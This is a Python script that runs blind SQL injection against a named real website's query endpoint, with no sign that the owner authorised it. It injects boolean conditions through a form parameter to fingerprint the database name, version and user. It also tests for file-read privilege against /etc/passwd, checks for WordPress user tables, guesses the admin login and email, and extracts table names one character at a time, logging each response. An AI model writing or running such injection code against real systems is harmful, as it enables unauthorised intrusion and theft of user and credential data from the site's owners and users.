import json,sys,time,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "M"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
def call(cond,timeout=40):
    v="ON') OR ("+cond
    t=time.time()
    try: r=S.post(B,data={"qcmd":"srcSources","qfmt":"json","sProvinces":v},timeout=timeout,verify=False)
    except Exception as e: return v,{"err":str(e)[:100]}
    return v,{"s":r.status_code,"len":len(r.text),"body":r.text[:120]}
C={
"M":[("db_seeds","(SELECT database())='seeds"),
     ("db_s","(SELECT database()) LIKE 's%"),
     ("db_seeds1","(SELECT database())='seeds1"),
     ("db_seeds_1","(SELECT database())='seeds_1"),
     ("ver8","(SELECT @@version) LIKE '8%"),
     ("ver5","(SELECT @@version) LIKE '5%"),
     ("userseed","(SELECT user()) LIKE 'seed%"),
     ("filepriv","(SELECT LOAD_FILE('/etc/passwd')) LIKE '%root%"),
     ("wpusers","(SELECT COUNT(*) FROM information_schema.tables WHERE table_name='wp_users')>0"),
     ("wpuser_bob","(SELECT user_login FROM seeds.wp_users WHERE ID=1)='bob"),
     ("wpemail","(SELECT user_email FROM seeds.wp_users WHERE ID=1) LIKE 'bob%"),
     ("ntab","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>50")],
"R":[("wpseeds1","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name='wp_users')>0 AND '1"),
     ("wpschema_seeds","(SELECT table_schema FROM information_schema.tables WHERE table_name='wp_users' LIMIT 1)='seeds"),
     ("users_tbl","(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name='users')>0 AND '1"),
     ("c1_s","(SELECT SUBSTR(table_name FROM 1 FOR 1) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%\\_config' LIMIT 1)='s"),
     ("c1_w","(SELECT SUBSTR(table_name FROM 1 FOR 1) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%\\_config' LIMIT 1)='w"),
     ("c1_c","(SELECT SUBSTR(table_name FROM 1 FOR 1) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%\\_config' LIMIT 1)='c"),
     ("c1_t","(SELECT SUBSTR(table_name FROM 1 FOR 1) FROM information_schema.tables WHERE table_schema='seeds_1' AND table_name LIKE '%\\_config' LIMIT 1)='t")],
}
out={"slice":sl,"res":{}}
for tag,cond in C[sl]:
    v,rec=call(cond); out["res"][tag]={"cond":cond,**rec}
    log("REQ",tag,"len",rec.get("len"),rec.get("s"),rec.get("err",""),"|",rec.get("body","")[:80].replace("\n"," "))
json.dump(out,open("seeds9_out_%s.json"%sl,"w"),indent=1); log("DONE")
